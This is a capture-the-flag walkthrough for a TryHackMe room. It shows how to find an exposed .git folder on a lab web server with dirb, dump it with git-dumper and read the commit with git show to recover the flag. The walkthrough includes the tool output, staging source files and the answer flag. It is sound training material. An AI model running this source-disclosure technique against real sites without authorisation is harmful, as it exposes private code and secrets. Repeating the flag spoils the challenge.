# Walkthrough — Byte Lotus (.git Source Disclosure)

Challenge Link: https://tryhackme.com/room/hh-room404-804573bf?ref=anti-bounce

1. Open the site: http://10.49.164.138:8080

2. From the challenge I understand I need to discover a hidden path and dump the source code.

3. Enumerate directories with `dirb`:

```
dirb http://10.49.164.138:8080
-----------------
DIRB v2.22
By The Dark Raver
-----------------
START_TIME: Thu Dec 17 11:56:55 2026
URL_BASE: http://10.49.164.138:8080/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
-----------------
GENERATED WORDS: 4612
---- Scanning URL: http://10.49.164.138:8080/ ----
+ http://10.49.164.138:8080/.git/HEAD (CODE:200|SIZE:21)
^C> Testing: <http://10.49.164.138:8080/backoffice>
```

Found one thing: a `.git` folder exposed on the server.

4. Now, I went .git folder and found many files and i dont know how to dump all of them. And tried with wget but didnt got the result i wanted:

```
[+]wget <http://10.49.164.138:8080/.git/>
--2026-12-17 12:00:15--  http://10.49.164.138:8080/.git/
Connecting to 10.49.164.138:8080... connected.
HTTP request sent, awaiting response... 200 OK
Length: 437 [text/html]
Saving to: ‘index.html’
index.html                                               100%[===============================================================================================================================>]     437  --.-KB/s    in 0.01s
2026-12-17 12:00:15 (42.6 KB/s) - ‘index.html’ saved [437/437]
```

5. Found a tool called `git-dumper` (installed via pip3).

6. `mkdir temp`

7. `cd temp`

8. Dump the full `.git` folder with git-dumper:

```
git-dumper http://10.49.164.138:8080/.git/ .
Warning: Destination '.' is not empty
[-] Testing http://10.49.164.138:8080/.git/HEAD [200]
[-] Testing http://10.49.164.138:8080/.git/ [200]
[-] Fetching .git recursively
[-] Fetching http://10.49.164.138:8080/.git/ [200]
[-] Fetching http://10.49.164.138:8080/.gitignore [404]
[-] http://10.49.164.138:8080/.gitignore responded with status code 404
[-] Fetching http://10.49.164.138:8080/.git/description [200]
[-] Fetching http://10.49.164.138:8080/.git/HEAD [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/ [200]
[-] Fetching http://10.49.164.138:8080/.git/refs/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/0f/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/0a/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/25/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/fa/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/a5/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/info/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/pack/ [200]
[-] Fetching http://10.49.164.138:8080/.git/index [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/0a/12caa4e52a965e89e5eccf5760924b21aacbf7 [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/25/75ab073f67615a27135663ed36794c2d2584fb [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/fa/45dbd69394ea9e13683d9efb6a0220daac59d4 [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/a5/965c580fee91d852e5b19a8290da02d2926523 [200]
[-] Fetching http://10.49.164.138:8080/.git/refs/heads/ [200]
[-] Fetching http://10.49.164.138:8080/.git/objects/0f/13550b4cb13e9f30c61d5b342c532d21e45bda [200]
[-] Fetching http://10.49.164.138:8080/.git/refs/tags/ [200]
[-] Fetching http://10.49.164.138:8080/.git/logs/ [200]
[-] Fetching http://10.49.164.138:8080/.git/info/ [200]
[-] Fetching http://10.49.164.138:8080/.git/config [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/ [200]
[-] Fetching http://10.49.164.138:8080/.git/COMMIT_EDITMSG [200]
[-] Fetching http://10.49.164.138:8080/.git/branches/ [200]
[-] Fetching http://10.49.164.138:8080/.git/logs/refs/ [200]
[-] Fetching http://10.49.164.138:8080/.git/logs/HEAD [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/post-update.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/info/exclude [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/fsmonitor-watchman.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/commit-msg.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-applypatch.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-commit.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/applypatch-msg.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-push.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-rebase.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/update.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/logs/refs/heads/ [200]
[-] Fetching http://10.49.164.138:8080/.git/logs/refs/heads/main [200]
[-] Fetching http://10.49.164.138:8080/.git/refs/heads/main [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-merge-commit.sample [200]
[-] Fetching http://10.49.164.138:8080/.git/hooks/pre-receive.sample [200]
.. ..
```

Downloaded the whole repository. Now the git enumeration phase:

```
git show
```

Result:

```diff
commit 0f13550b4cb13e9f30c61d5b342c532d21e45bda (HEAD -> main)
Author: night-shift <dev@byte-lotus.internal>
Date:   Sun Nov 2 02:14:00 2025 +0000

initial Byte Lotus guest platform

diff --git a/README.md b/README.md
new file mode 100644
index 0000000..a5965c5
--- /dev/null
+++ b/README.md
@@ -0,0 +1,6 @@
+# Byte Lotus — Guest Experience Platform
+
+Internal staging repository for the guest app and concierge personalization
+service. Do not deploy this folder to production.
+
+Staging flag (remove before launch): THM{byt3_l0tus_n3v3r_f0rg3ts}
diff --git a/app.js b/app.js
new file mode 100644
index 0000000..2575ab0
--- /dev/null
+++ b/app.js
@@ -0,0 +1,8 @@
+// Byte Lotus guest app — front-end stub
+// concierge personalization is served from the profiling service.
+const API = "/api/guest";
+async function greet() {
+  // TODO: wire to live endpoint before launch
+  console.log("welcome back. your usual?");
+}
+greet();
diff --git a/index.html b/index.html
new file mode 100644
index 0000000..0a12caa
--- /dev/null
+++ b/index.html
@@ -0,0 +1,52 @@
+<!DOCTYPE html>
+<html lang="en">
+<head>
+<meta charset="utf-8">
+<meta name="viewport" content="width=device-width, initial-scale=1">
+<title>Byte Lotus &mdash; Stay Noticed</title>
+<style>
+  :root { --ink:#e8e4d8; --bg:#0c0e0d; --accent:#c8a96a; --muted:#6f7370; }
+  * { box-sizing:border-box; margin:0; padding:0; }
+  body { background:var(--bg); color:var(--ink); font-family:Georgia,'Times New Roman',serif;
+         min-height:100vh; display:flex; flex-direction:column; }
+  .bar { display:flex; justify-content:space-between; align-items:center;
+         padding:22px 40px; border-bottom:1px solid rgba(200,169,106,.18);
+         letter-spacing:.32em; font-size:13px; text-transform:uppercase; color:var(--accent); }
+  .bar nav a { margin-left:26px; color:var(--muted); text-decoration:none; }
+  .bar nav a:hover { color:var(--accent); }
+  main { flex:1; display:flex; flex-direction:column; justify-content:center;
+         max-width:720px; margin:0 auto; padding:60px 32px; }
+  .lotus { font-size:13px; letter-spacing:.5em; color:var(--accent); text-transform:uppercase; }
+  h1 { font-size:54px; font-weight:normal; line-height:1.1; margin:18px 0 28px;
+       font-family:'Didot','Bodoni MT',Georgia,serif; }
+  p.lead { font-size:18px; line-height:1.8; color:#cfcabb; }
+  .cta { margin-top:38px; }
+  .cta a { display:inline-block; border:1px solid var(--accent); color:var(--accent);
+           padding:13px 28px; text-decoration:none; letter-spacing:.18em; font-size:13px;
+           text-transform:uppercase; transition:.2s; }
+  .cta a:hover { background:var(--accent); color:var(--bg); }
+  footer { padding:20px 40px; border-top:1px solid rgba(200,169,106,.12);
+           color:var(--muted); font-size:12px; letter-spacing:.12em; display:flex; justify-content:space-between; }
+</style>
+</head>
+<body>
+  <div class="bar">
+    <div>&#10048; BYTE&nbsp;LOTUS</div>
+    <nav><a href="#">Rooms</a><a href="#">The App</a><a href="#">Concierge</a><a href="#">Stay</a></nav>
+  </div>
+  <main>
+    <div class="lotus">&mdash; arrivals &mdash;</div>
+    <h1>Byte&nbsp;Lotus</h1>
+    <p class="lead">
+      At BYTE LOTUS Hotel, we believe comfort begins before you arrive. Our
+      intelligent guest experience platform helps us anticipate your needs,
+      streamline your stay, and ensure every moment feels effortless.
+    </p>
+    <div class="cta"><a href="/booking">Reserve a stay</a></div>
+  </main>
+  <footer>
+    <span>BYTE LOTUS HOSPITALITY GROUP</span>
+    <span>guest experience platform &middot; build staging</span>
+  </footer>
+</body>
+</html>
```

** Flag:  THM{byt3_l0tus_n3v3r_f0rg3ts}**
